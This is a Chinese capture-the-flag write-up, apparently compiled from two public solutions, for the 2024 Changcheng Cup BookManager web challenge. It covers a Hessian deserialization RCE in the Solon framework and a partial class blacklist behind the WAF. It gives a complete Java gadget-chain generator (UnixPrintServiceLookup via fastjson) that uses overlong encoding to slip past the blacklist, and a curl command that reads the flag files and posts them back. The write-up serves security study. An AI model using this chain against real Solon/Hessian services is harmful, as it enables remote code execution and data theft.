---
赛事: 第二届“长城杯”（2024，暨第十八届 CISCN 创新实践能力赛）
年份: 2024
阶段: 初赛
题目: BookManager
方向: Web
来源: https://p0lar1ght.github.io/posts/第十八届国赛暨第二届长城杯_WEB_bookmanager题解/ ; https://xz.aliyun.com/news/16315
抓取时间: 2026-12-13
完整度: 完整
---

# BookManager（Web · 长城杯 2024 初赛）

## 题面

官方题面：无（README 中该题为空描述）。

解出 0 队，分值 500。附件 `attachments/bookmanager.zip` 内为 `bookmanager.jar`（2,744,568 B）。

## 分析：路由与入口

反编译 `bookmanager.jar`，框架是国产的 **Solon**（`org.noear.solon`），不是 Spring。

`ApiGateway` 里把 `BookServiceImpl` 挂到 `book` 路径下，因此对外接口是：

```
/api/rest/book/getBook
/api/rest/book/getAllBooks
/api/rest/book/addBook
```

## 分析：漏洞点

官方 issue：<https://github.com/opensolon/solon/issues/73>

Solon 使用 `Gateway` 且引入 `solon.serialization.hessian` 依赖时，**带参数的 API 在 `Content-Type: application/hessian` 下会把请求 body 交给 Hessian 反序列化**，直接 RCE。

本地调试验证，请求：

```http
POST /api/rest/book/addBook HTTP/1.1
Content-Type: application/hessian
Host: 127.0.0.1:8080

<hessian2 bytes>
```

调用栈（p0lar1ght 记录，节选关键帧）：

```
changeBody:177, HessianActionExecutor (org.noear.solon.serialization.hessian)
buildArgs:61, ActionExecuteHandlerDefault (org.noear.solon.core.handle)
executeHandle:47, ActionExecuteHandlerDefault (org.noear.solon.core.handle)
executeDo:329, Action (org.noear.solon.core.handle)
handle0:224, Gateway (org.noear.solon.core.handle)
handle:167, Gateway (org.noear.solon.core.handle)
handleMain:33, RouterHandler (org.noear.solon.core.route)
```

## 分析：KMP 流量 WAF 与黑名单

`HessianActionExecutor.changeBody` 在 `readObject()` 之前调用了 `this.tested(body)`，`tested()` 是**基于 KMP 匹配算法的流量检测 WAF**，把 body 当字节流扫危险类名，命中就返回 `null` 阻止反序列化。

从 `testCases` 还原出的黑名单（部分，p0lar1ght 整理）包含：

```
bsh.  ch.qos.logback.  core.  db.  clojure.
com.alibaba.citrus.springext.support.parser.
com.alibaba.citrus.springext.util.SpringExtUtil.
com.alibaba.druid.pool.  com.alibaba.hotcode.internal.
org.apache.commons.collections.functors.
com.alipay.custrelation.service.model.redress.
com.alipay.oceanbase.obproxy.druid.pool.
com.caucho.config.types.  com.caucho.hessian.test.  com.caucho.naming.
com.ibm.jtc.jax.xml.bind.v2.runtime.unmarshaller.
com.ibm.xltxe.rnm1.xtq.bcel.util.  com.mchange.v2.c3p0.
com.mysql.jdbc.util.  com.rometools.rome.feed.
com.sun.corba.se.impl.  com.sun.corba.se.spi.orbutil.
com.sun.jndi.ldap  com.sun.jndi.rmi.  com.sun.jndi.toolkit.
com.sun.org.apache.bcel.internal.  com.sun.org.apache.xalan.internal.
com.sun.rowset.  com.sun.xml.internal.bind.v2.
com.taobao.vipserver.  commons.collections.functors.
groovy.lang.  java.awt.  java.beans.
java.lang.ProcessBuilder  java.lang.Runtime
java.rmi.server.  java.security.  java.util.ServiceLoader
java.util.StringTokenizer  javassist.bytecode.annotation.
javassist.tools.web.Viewer  javassist.util.proxy.
javax.imageio.  javax.imageio.spi.  javax.management.
javax.media.jai.remote.  javax.naming.  javax.script.
javax.sound.sampled.  javax.swing.  javax.xml.transform.
net.bytebuddy.dynamic.loading.
oracle.jdbc.connector.  oracle.jdbc.pool.
org.apache.aries.transaction.jms.  org.apache.bcel.util.
org.apache.carbondata.core.scan.expression.
org.apache.commons.beanutils.  org.apache.commons.codec.binary.
org.apache.commons.collec...
yaml.snakeyaml.tokens.  pstore.shaded.
org.apache.commons.collections.
sun.rmi.server.  sun.rmi.transport.
weblogic.ejb20.internal.  weblogic.jms.common.
```

（完整列表见 xz 16315 与 p0lar1ght 原文截图/清单。）

## 分析：绕过思路 —— sun.print. 空档

对比官方 hessian-lite 与题目 jar 里的黑名单，发现 **`sun.print.` 没被禁**（这个空档只在 Unix 上可用，因为对应 gadget 是 `sun.print.UnixPrintServiceLookup`）。

`UnixPrintServiceLookup#getDefaultPrintService` 会走 `lpcFirstCom` 命令数组执行系统命令，正好需要“调用任意 getter”的能力：

- `com.alibaba.fastjson.JSONObject#toString` 在反序列化时会遍历 map 内对象的 getter；
- 用 `com.sun.org.apache.xpath.internal.objects.XString` 触发 `JSONObject#toString`（`XString.equals`/`toString` 与 `HashMap` 的 `hashCode` 碰撞组合，标准 fastjson 链）。

p0lar1ght 给出的完整 gadget 生成器（`ysoserial.Hessian2.fastjson.XStringToGeter`，节选核心）：

```java
String cmd = "touch /app/success";

Field theUnsafe = Unsafe.class.getDeclaredField("theUnsafe");
theUnsafe.setAccessible(true);
Unsafe unsafe = (Unsafe) theUnsafe.get(null);
Object unixPrintServiceLookup = unsafe.allocateInstance(UnixPrintServiceLookup.class);
setFieldValue(unixPrintServiceLookup, "cmdIndex", 0);
setFieldValue(unixPrintServiceLookup, "osname", "xx");
setFieldValue(unixPrintServiceLookup, "lpcFirstCom", new String[]{cmd, cmd, cmd});

JSONObject jsonObject = new JSONObject();
jsonObject.put("xx", unixPrintServiceLookup);

XString xString = new XString("xx");
HashMap map1 = new HashMap();
HashMap map2 = new HashMap();
map1.put("yy", jsonObject);
map1.put("zZ", xString);
map2.put("yy", xString);
map2.put("zZ", jsonObject);

HashMap s = new HashMap();
setFieldValue(s, "size", 2);
Class nodeC = Class.forName("java.util.HashMap$Node");
Constructor nodeCons = nodeC.getDeclaredConstructor(int.class, Object.class, Object.class, nodeC);
nodeCons.setAccessible(true);
Object tbl = Array.newInstance(nodeC, 2);
Array.set(tbl, 0, nodeCons.newInstance(0, map1, map1, null));
Array.set(tbl, 1, nodeCons.newInstance(0, map2, map2, null));
setFieldValue(s, "table", tbl);

ByteArrayOutputStream bos = new ByteArrayOutputStream();
Hessian2OutputWithOverlongEncoding hessianOutput = new Hessian2OutputWithOverlongEncoding(bos);
hessianOutput.setSerializerFactory(new SerializerFactory());
hessianOutput.getSerializerFactory().setAllowNonSerializable(true);
hessianOutput.writeObject(s);
hessianOutput.flushBuffer();
System.out.println(Base64.getEncoder().encodeToString(bos.toByteArray()));
```

注意 `Hessian2OutputWithOverlongEncoding`：用超长编码（overlong encoding）把类名长度字段写成非最短形式，从而让 KMP 匹配器扫不到黑名单字符串。

## 分析：无回显怎么办

`addBook` / `getAllBooks` 是天然的“写入 + 读取”组合：`getAllBooks` 会把所有 book 记录吐回来。所以命令改成把 flag 通过 HTTP 回灌进自己：

```bash
curl -X POST http://127.0.0.1:8080/api/rest/book/addBook \
  -H "Content-Type: application/json" \
  -d '{"bookId": 1, "title": "'$(cat /app/flag)'", "author": "'$(cat /flag)'", "publishDate": "2025-01-01", "price": 13.14}'
```

然后 `GET /api/rest/book/getAllBooks` 看回显。flag 位置需猜，通常是 `/flag` 或 `/readFlag`（p0lar1ght 原话：实战意义不详，点到为止，不确定是否官方解）。

## 补充线索（xz 16315）

- 反序列化触发点 `org.noear.solon.serialization.hessian/HessianActionExecutor.java` 的 `changeBody`；
- 确认题目 jar 内 `com.alibaba/hessian-lite 3.2.13` 的 `ClassFactory` 被改过（出题人加 WAF 的证据）。

## 说明

本题 0 解。上述两条公开题解都是赛后复现，均未给出最终 flag 明文，本文不编造。

## 来源

- <https://p0lar1ght.github.io/posts/第十八届国赛暨第二届长城杯_WEB_bookmanager题解/>
- <https://xz.aliyun.com/news/16315>（2024 CISCN & 第二届长城杯铁人三项赛 0解Web BookManager 题解）
- <https://github.com/opensolon/solon/issues/73>
